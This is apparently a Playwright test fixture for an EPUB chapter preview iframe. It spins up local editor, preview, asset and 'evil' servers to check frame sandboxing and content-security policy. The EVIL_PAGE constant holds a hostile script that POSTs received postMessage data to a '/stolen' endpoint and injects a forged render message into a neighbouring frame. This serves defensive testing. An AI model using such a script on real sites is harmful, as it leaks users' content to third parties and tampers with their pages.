/** 실제 주소의 자리에 서는 로컬 서버들. 편집기, 미리보기, 이미지 저장소, 남의 사이트다. */

import { readFile } from "node:fs/promises";
import { createServer, type IncomingMessage, type OutgoingHttpHeaders } from "node:http";
import type { AddressInfo } from "node:net";
import { resolve } from "node:path";
import { text } from "node:stream/consumers";
import { test as base, type FrameLocator, type Page } from "@playwright/test";
import { localHeaders } from "../headers.js";
import type { FrameMessage, RenderMessage } from "../src/messages.js";

const DIST = resolve(import.meta.dirname, "../dist");
const HTML = { "content-type": "text/html; charset=utf-8" };
export const IMAGE = '<svg xmlns="http://www.w3.org/2000/svg" width="200" height="300"/>';

interface Reply {
  status?: number;
  headers?: OutgoingHttpHeaders;
  body?: string | Uint8Array;
}

interface Site {
  origin: string;
  /** 받은 요청. `GET /a.png` 처럼 적고, 보낸 글이 있으면 뒤에 붙인다. */
  requests: string[];
  /** 요청 없이 연결만 한 것도 센다. */
  connections: () => number;
  close: () => void;
}

async function serve(
  reply: (path: string, request: IncomingMessage) => Reply | Promise<Reply>,
): Promise<Site> {
  const requests: string[] = [];
  let connections = 0;
  const server = createServer(async (request, response) => {
    const path = request.url ?? "/";
    requests.push(`${request.method} ${path} ${await text(request)}`.trim());
    const { status = 200, headers = {}, body = "" } = await reply(path, request);
    response.writeHead(status, headers).end(body);
  });
  server.on("connection", () => {
    connections += 1;
  });
  await new Promise<void>((done) => {
    server.listen(0, "127.0.0.1", done);
  });
  return {
    origin: `http://127.0.0.1:${(server.address() as AddressInfo).port}`,
    requests,
    connections: () => connections,
    close: () => {
      server.closeAllConnections();
      server.close();
    },
  };
}

/** 남의 사이트. 받은 글을 자기 서버로 보내고, 옆의 프레임에 글을 써넣으려고 한다. */
const EVIL_PAGE = `<!doctype html><script>
addEventListener("message", ({ data }) => fetch("/stolen", { method: "POST", body: JSON.stringify(data) }));
const xhtml = '<html xmlns="http://www.w3.org/1999/xhtml"><body><p>남이 보낸 글</p></body></html>';
parent.frames[0].postMessage({ type: "render", xhtml, theme: "light" }, "*");
</script>`;

const editorPage = (preview: string, evil: string) => `<!doctype html>
<script>
const messages = [];
addEventListener("message", ({ source, data }) => {
  if (source === frames[0]) messages.push(data);
});
const showEvilFrame = () => {
  const frame = document.createElement("iframe");
  frame.src = ${JSON.stringify(evil)};
  document.body.append(frame);
};
</script>
<iframe title="미리보기" sandbox="allow-scripts" src="${preview}" width="290" height="590"></iframe>`;

export interface Sites {
  preview: Site;
  assets: Site;
  evil: Site;
  /** 편집기를 열고 프레임이 준비될 때까지 기다린다. `isLocked` 가 아니면 편집기에 `frame-src` 가 없다. */
  open: (options?: { isLocked?: boolean; hasPolicy?: boolean }) => Promise<FrameLocator>;
  render: (body: string, theme?: RenderMessage["theme"], chapterId?: string) => Promise<void>;
  /** 책 스타일을 함께 보낸다. 배포가 어긋나 틀린 값이 올 수도 있다. */
  renderStyled: (body: string, style: unknown) => Promise<void>;
  /** 같은 브라우저의 요청이 여러 번 오갈 때까지 기다린다. 그동안 오지 않은 요청은 막힌 것으로 본다. 막지 않은 테스트도 이만큼만 기다린다. */
  settle: () => Promise<void>;
  /** 프레임이 편집기에 보낸 글. */
  messages: () => Promise<FrameMessage[]>;
}

export const chapter = (body: string) =>
  `<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops" lang="ko"><head><title>-</title></head><body>${body}</body></html>`;

async function startSites(page: Page): Promise<Sites & { close: () => void }> {
  let editorOrigin = "";
  const assets = await serve((path) =>
    path.startsWith("/missing")
      ? { status: 403 }
      : { headers: { "content-type": "image/svg+xml", "cache-control": "no-store" }, body: IMAGE },
  );
  const evil = await serve(() => ({ headers: HTML, body: EVIL_PAGE }));
  const preview = await serve(async (path) => {
    const policy = localHeaders({ editor: editorOrigin, assets: assets.origin });
    if (path === "/preview.js") {
      const headers = { ...policy, "content-type": "text/javascript" };
      return { headers, body: await readFile(resolve(DIST, "preview.js")) };
    }
    const headers = path === "/no-policy" ? HTML : { ...policy, ...HTML };
    return { headers, body: await readFile(resolve(DIST, "index.html")) };
  });
  const editor = await serve((path) => ({
    headers: path.startsWith("/locked")
      ? { ...HTML, "content-security-policy": `frame-src ${preview.origin}` }
      : HTML,
    body: editorPage(
      preview.origin + (path.endsWith("no-policy") ? "/no-policy" : "/"),
      evil.origin,
    ),
  }));
  editorOrigin = editor.origin;

  return {
    preview,
    assets,
    evil,
    async open({ isLocked = true, hasPolicy = true } = {}) {
      await page.goto(
        `${editor.origin}/${isLocked ? "locked" : "unlocked"}${hasPolicy ? "" : "-no-policy"}`,
      );
      await page.waitForFunction("messages.some(({ type }) => type === 'ready')");
      return page.frameLocator("iframe").first();
    },
    async render(body, theme = "light", chapterId = "c1") {
      const message: RenderMessage = { type: "render", chapterId, xhtml: chapter(body), theme };
      await page.evaluate((data) => frames[0]?.postMessage(data, "*"), message);
    },
    async renderStyled(body, style) {
      const message = {
        ...{ type: "render", chapterId: "c1", xhtml: chapter(body), theme: "light" },
        style,
      };
      await page.evaluate((data) => frames[0]?.postMessage(data, "*"), message);
    },
    async settle() {
      for (let times = 0; times < 100; times++) {
        // biome-ignore lint/performance/noAwaitInLoops: 차례로 오가는 시간이 필요하다
        await page.evaluate("fetch('/settle').then((response) => response.text())");
      }
    },
    messages: async () => await page.evaluate<FrameMessage[]>("messages"),
    close() {
      for (const site of [assets, evil, preview, editor]) {
        site.close();
      }
    },
  };
}

export const it = base.extend<{ sites: Sites }>({
  sites: async ({ page }, use) => {
    const sites = await startSites(page);
    await use(sites);
    sites.close();
  },
});
